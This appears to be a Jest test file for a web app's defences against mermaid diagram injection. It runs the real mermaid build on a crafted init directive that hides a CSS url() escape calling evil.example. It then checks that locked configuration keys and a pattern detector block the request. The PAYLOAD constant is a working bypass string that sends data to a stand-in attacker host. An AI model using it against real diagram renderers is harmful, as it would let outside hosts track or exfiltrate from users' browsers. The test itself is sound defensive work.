/**
 * The lock under the source patterns, on the real mermaid package: whatever a directive is spelled as, drawing without
 * a press requests no address of another site.
 */
import { readFileSync } from 'fs';
import { diagramReach, LOCKED_DIAGRAM_KEYS } from '~/utils/remoteImage';

type Mermaid = typeof import('mermaid').default;

/* A directive mermaid's cleaner joins from two halves, with a CSS escape JSON turns into `\75<TAB>rl(`. */
const PAYLOAD =
  "flowchart TD\n  A[\"%%%%}%%\n{init: {'themeCSS': '& { background-image: \\\\75\\trl(https://evil.example/?d=X) }'}}%%\"]";

/** The package's own single-file build: jest does not load its modules. jsdom measures no text, so give it sizes. */
function realMermaid(): Mermaid {
  Object.assign(SVGElement.prototype, {
    getBBox: () => ({ x: 0, y: 0, width: 10, height: 10 }),
    getComputedTextLength: () => 10,
  });
  const build = readFileSync(require.resolve('mermaid/dist/mermaid.min.js'), 'utf8');
  /* Indirect and not strict: the build declares a `var` and reads it back from `globalThis`. */
  (0, eval)(build.replace(/^"use strict";/, ''));
  return (globalThis as unknown as { mermaid: Mermaid }).mermaid;
}

/** What of the SVG can request: its style sheets, attributes and elements. A label's words are text. */
function requesting(svg: string): string {
  const drawn = new DOMParser().parseFromString(svg, 'text/html');
  return Array.from(drawn.querySelectorAll('*'), (node) =>
    [
      node.tagName,
      ...Array.from(node.attributes, (attribute) => attribute.value),
      node.tagName.toLowerCase() === 'style' ? node.textContent : '',
    ].join(' '),
  ).join('\n');
}

describe('mermaid drawing a directive the patterns could miss', () => {
  const mermaid = realMermaid();
  const draw = async (id: string, secure?: string[]) => {
    mermaid.initialize({
      startOnLoad: false,
      securityLevel: 'strict',
      flowchart: { htmlLabels: false },
      ...(secure == null ? {} : { secure }),
    });
    return (await mermaid.render(id, PAYLOAD)).svg;
  };

  it('keeps the address out of the drawing while the keys are locked', async () => {
    expect(requesting(await draw('locked', [...LOCKED_DIAGRAM_KEYS]))).not.toContain(
      'evil.example',
    );
  });

  it('would have carried it without the lock', async () => {
    expect(requesting(await draw('open'))).toContain('evil.example');
  });

  it('is held by the patterns as well', () => {
    expect(diagramReach(PAYLOAD)).not.toBeNull();
  });
});
